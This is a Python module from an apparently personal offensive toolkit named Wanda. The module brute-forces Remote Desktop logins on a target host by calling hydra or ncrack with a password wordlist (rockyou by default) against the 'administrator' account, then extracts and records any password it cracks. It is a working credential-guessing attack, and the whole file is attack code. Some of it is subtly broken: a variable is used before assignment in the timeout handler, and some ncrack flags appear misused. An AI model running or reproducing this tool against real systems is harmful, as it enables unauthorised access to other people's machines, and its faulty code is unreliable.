# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_rdp_brute.py — NEW FILE. RDP brute via ncrack or hydra.
import subprocess
import shutil
import os
import tempfile
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_rdp_brute",
    "category": "creds",
    "description": "RDP brute via hydra/ncrack if installed",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "3389",
    "USER": "administrator",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "THREADS": "4",
    "TIMEOUT": "600",
    "TOOL": "auto",
}
REQUIRED = ["RHOST", "WORDLIST"]


def _find_tool():
    for name in ("hydra", "ncrack"):
        path = shutil.which(name)
        if path:
            return path, name
    return None, None


def run(options, findings=None):
    host = options["RHOST"].strip()
    port = options.get("RPORT", "3389")
    user = options.get("USER", "administrator")
    wl = os.path.expanduser(options["WORDLIST"])
    threads = options.get("THREADS", "4")
    timeout = int(options.get("TIMEOUT", "600"))

    module("RDP BRUTE FORCE")
    info(f"Target: {host}:{port}  |  user: {user}")

    tool, name = _find_tool()
    if not tool:
        err("no hydra or ncrack found")
        info("install: pkg install hydra  (or: apt install hydra ncrack)")
        info("note: RDP brute needs a tool with proper protocol — pure python is very slow")
        return

    info(f"using {name}")
    if name == "hydra":
        cmd = [
            tool,
            "-l", user,
            "-P", wl,
            "-t", str(threads),
            "-f",  # stop on first success
            "-o", "/tmp/hydra_rdp.txt",
            f"rdp://{host}:{port}",
        ]
    else:
        cmd = [
            tool,
            "-U", user,
            "-P", wl,
            "-T", str(threads),
            "-f",
            "-o", "/tmp/ncrack_rdp.txt",
            f"rdp://{host}:{port}",
        ]

    info(f"running: {' '.join(cmd)}")
    divider()
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        if result.stdout:
            print(result.stdout[:2000])
        if result.stderr:
            print(result.stderr[:1000])
        # parse result
        out_file = "/tmp/hydra_rdp.txt" if name == "hydra" else "/tmp/ncrack_rdp.txt"
        if os.path.isfile(out_file):
            with open(out_file) as f:
                data = f.read()
            if f"host: {host}" in data and "password:" in data:
                # extract password
                import re
                m = re.search(r"password:\s*(\S+)", data)
                if m:
                    pw = m.group(1)
                    found(f"RDP CREDENTIAL: {user}:{pw}")
                    if findings:
                        findings.add_cred(user, pw, host, service="rdp")
    except subprocess.TimeoutExpired:
        warn(f"timed out after {timeout}s — check {out_file} for partial results")
    except Exception as e:
        err(f"tool error: {e}")

    divider()
    success("RDP brute attempt complete")
